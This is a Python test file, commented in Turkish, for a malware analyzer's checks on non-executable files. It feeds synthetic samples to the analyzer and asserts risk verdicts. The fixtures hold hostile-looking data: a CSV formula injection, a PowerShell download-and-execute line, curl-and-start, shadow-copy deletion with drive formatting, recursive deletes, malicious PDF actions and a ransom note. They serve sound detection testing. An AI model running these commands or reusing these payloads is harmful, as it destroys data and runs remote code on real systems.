"""PE olmayan dosyaların denetimi. Tüm örnekler sentetik ve zararsızdır."""

from __future__ import annotations

import io
import time
import zipfile
import zlib

import pytest

from ransomaware.config import Settings
from ransomaware.decision import apply_guardrails, format_policy
from ransomaware.domain import Evidence, RiskLevel, SampleFile
from ransomaware.pipeline import AnalysisPipeline
from ransomaware.static import StaticAnalyzer
from ransomaware.static.formats import inspect_format, name_findings

PNG = b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 4
FAKE_PE = b"MZ" + b"\x00" * 58 + (0x80).to_bytes(4, "little") + b"\x00" * 64 + b"PE\x00\x00"


def _zip(**files: str) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, content in files.items():
            zf.writestr(name, content)
    return buf.getvalue()


def _docx(**extra: str) -> bytes:
    return _zip(
        **{"[Content_Types].xml": "<Types/>", "word/document.xml": "<w:t>ödev</w:t>"}, **extra
    )


def _pdf(body: bytes = b"") -> bytes:
    return b"%PDF-1.7\n1 0 obj<</Type/Catalog>>endobj\n" + body + b"\n%%EOF"


def _object_stream(content: bytes, filter_name: bytes = b"FlateDecode") -> bytes:
    return (
        b"2 0 obj<</Type/ObjStm/Filter/"
        + filter_name
        + b">>stream\n"
        + zlib.compress(content)
        + b"\nendstream endobj"
    )


_REMOTE = (
    '<Relationship Id="1" Type="http://x/attachedTemplate" Target="http://x/a.dotm" '
    'TargetMode="External"/>'
)
_LINK = '<Relationship Id="1" Type="http://x/hyperlink" Target="http://x" TargetMode="External"/>'


@pytest.mark.parametrize(
    ("name", "data", "expected"),
    [
        # Zararsız günlük dosyalar
        ("foto.png", PNG, RiskLevel.SAFE),
        ("not.txt", "merhaba hocam, ödev ektedir".encode(), RiskLevel.SAFE),
        ("eski.txt", "şğıöç".encode("cp1254"), RiskLevel.SAFE),
        ("liste.csv", b"ad,aile\nx,lockbit\n", RiskLevel.SAFE),
        ("rapor.pdf", _pdf(), RiskLevel.SAFE),
        ("rapor.docx", _docx(), RiskLevel.SAFE),
        ("linkli.docx", _docx(**{"word/_rels/document.xml.rels": _LINK}), RiskLevel.SAFE),
        ("sayfa.html", b"<html><p>merhaba</p></html>", RiskLevel.SAFE),
        # Etkin veya gizlenmiş içerik
        ("foto.png", PNG + FAKE_PE, RiskLevel.SUSPICIOUS),
        ("foto.png", PNG + _zip(a="b"), RiskLevel.SUSPICIOUS),
        ("tablo.csv", b"a,=cmd|' /C calc'!A0\n", RiskLevel.SUSPICIOUS),
        (
            "rapor.pdf",
            _pdf(b"2 0 obj<</S/JavaScript/JS(app.alert(1))>>endobj"),
            RiskLevel.SUSPICIOUS,
        ),
        ("rapor.pdf", _pdf(b"2 0 obj<</S/J#61vaScript>>endobj"), RiskLevel.SUSPICIOUS),
        ("rapor.pdf", _pdf(_object_stream(b"<</S/Launch>>")), RiskLevel.SUSPICIOUS),
        ("rapor.docx", _docx(**{"word/vbaProject.bin": "x"}), RiskLevel.SUSPICIOUS),
        ("rapor.docx", _docx(**{"word/_rels/settings.xml.rels": _REMOTE}), RiskLevel.SUSPICIOUS),
        ("a.rtf", rb"{\rtf1{\object\objdata 0105}}", RiskLevel.SUSPICIOUS),
        (
            "oku.txt",
            b"Your files have been encrypted. Pay bitcoin at http://x.onion to restore your files",
            RiskLevel.SUSPICIOUS,
        ),
        # Komut dosyaları: temiz görünse de "güvenli" denmez
        ("selam.bat", b"@echo off\r\necho merhaba\r\npause\r\n", RiskLevel.SAFE),
        ("derle.bat", b"@echo off\r\ncopy a.txt b.txt\r\n", RiskLevel.UNCERTAIN),
        ("derle.csproj", b"<Project><Exec Command='calc'/></Project>", RiskLevel.UNCERTAIN),
        ("a.library-ms", b"<libraryDescription/>", RiskLevel.UNCERTAIN),
        # Uzantısı tanınmayan metin: içeriğe göre
        ("uygulama.config", b"<configuration/>", RiskLevel.SAFE),
        ("a.xyz", b"curl http://x/a -o a & start a", RiskLevel.UNCERTAIN),
        ("a.xyz", b"\x00\x01yok", RiskLevel.UNCERTAIN),
        (
            "a.ps1",
            b"iex (New-Object Net.WebClient).DownloadString('http://x')",
            RiskLevel.SUSPICIOUS,
        ),
        ("a.bat", b"vssadmin delete shadows /all\r\nformat d:", RiskLevel.HIGH_RISK),
        ("resim.hta", PNG, RiskLevel.UNCERTAIN),
        # Denetlenemeyenler
        ("a.zip", _zip(**{"a.txt": "x"}), RiskLevel.UNCERTAIN),
        ("a.zip", _zip(**{"fatura.pdf.exe": "x"}), RiskLevel.SUSPICIOUS),
        ("sifreli.pdf", _pdf(b"trailer<</Encrypt 5 0 R>>"), RiskLevel.UNCERTAIN),
        ("yarim.pdf", _pdf(b"2 0 obj<<>>stream\nabc"), RiskLevel.UNCERTAIN),
        ("rapor.pdf", _pdf(_object_stream(b"x", b"LZWDecode")), RiskLevel.UNCERTAIN),
        ("a.exe", b"program degil", RiskLevel.UNCERTAIN),
        ("veri.xyz", b"\x00\x01\x02", RiskLevel.UNCERTAIN),
        (None, b"@echo off", RiskLevel.UNCERTAIN),
    ],
)
def test_format_verdicts(
    settings: Settings, tmp_path, name: str | None, data: bytes, expected: RiskLevel
) -> None:  # type: ignore[no-untyped-def]
    path = tmp_path / "x.sample"
    path.write_bytes(data)
    sha = "a" * 64
    evidence = Evidence(
        sample=SampleFile(path=path, sha256=sha, size=len(data), origin="t", display_name="x"),
        static=StaticAnalyzer().analyze(path, sha, name),
    )
    assert not evidence.static.is_pe
    assert format_policy(evidence) is expected
    # Ajanlar ne derse desin, denetlenememiş dosya "güvenli" olamaz.
    final, _ = apply_guardrails(RiskLevel.SAFE, evidence, settings)
    assert (final is RiskLevel.SAFE) == (expected is RiskLevel.SAFE)


def test_disguised_program_names() -> None:
    assert name_findings("fatura.pdf", is_pe=True)
    assert name_findings("fatura.pdf.exe", is_pe=True)
    assert name_findings("fatura\u202efdp.exe", is_pe=True)
    assert not name_findings("kurulum.exe", is_pe=True)
    assert not name_findings("surum.1.2.exe", is_pe=True)
    assert not name_findings("rapor.son.pdf", is_pe=False)


def test_zip_bomb_is_not_reported_as_inspected(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr("ransomaware.static.documents._MAX_INFLATED", 1000)
    fmt, _ = inspect_format(_docx(**{"word/big.xml": "a" * 100_000}), "a.docx")
    assert not fmt.inspected


def test_pipeline_explains_format_result(settings: Settings, tmp_path) -> None:  # type: ignore[no-untyped-def]
    doc = tmp_path / "derle.bat"
    doc.write_bytes(b"copy a b")
    pipeline = AnalysisPipeline.from_settings(settings, with_agents=False)
    result = pipeline.analyze(str(doc), "model")  # type: ignore[arg-type]
    assert result.explanation.startswith("Tür: Komut dosyası.")


# --------------------------------------------------------------------------- kilitleme denemeleri


def _docx_part(name: str, body: bytes) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml", b"<x/>")
        zf.writestr(name, body)
    return buf.getvalue()


@pytest.mark.parametrize(
    ("name", "data"),
    [
        ("a.bat", b"del /s " * 60_000),
        ("a.bat", b"certutil " * 60_000),
        ("a.bat", b"set-mppreference " * 30_000),
        ("a.bat", b"advfirewall " * 40_000),
        ("a.docx", _docx_part("word/_rels/a.rels", b"<Relationship " * 40_000)),
        ("a.docx", _docx_part("word/document.xml", b"<w:instrText " * 40_000)),
    ],
    ids=["del", "certutil", "mppreference", "advfirewall", "relationship", "instrtext"],
)
def test_crafted_repeats_do_not_stall_the_analyzer(name: str, data: bytes) -> None:
    """Eski kurallar bu dosyalarda dakikalarca sürüyor ve sunucuyu kilitliyordu."""
    start = time.perf_counter()
    inspect_format(data, name)
    assert time.perf_counter() - start < 5


@pytest.mark.parametrize(
    ("line", "found"),
    [
        ("del /s /q C:\\", True),
        ("echo a & rmdir /q /s %USERPROFILE%", True),
        ("del a.txt\n/s C:\\", False),  # parçalar aynı satırda değil
        ("/s C:\\ del", False),  # sıra ters
        ("del x\ndel /s C:\\", True),  # ilk satır tutmasa da sonraki satıra bakılır
    ],
)
def test_destructive_rule_needs_order_on_one_line(line: str, found: bool) -> None:
    ids = {f.id for f in inspect_format(line.encode(), "a.bat")[1]}
    assert ("S-destructive_command" in ids) is found
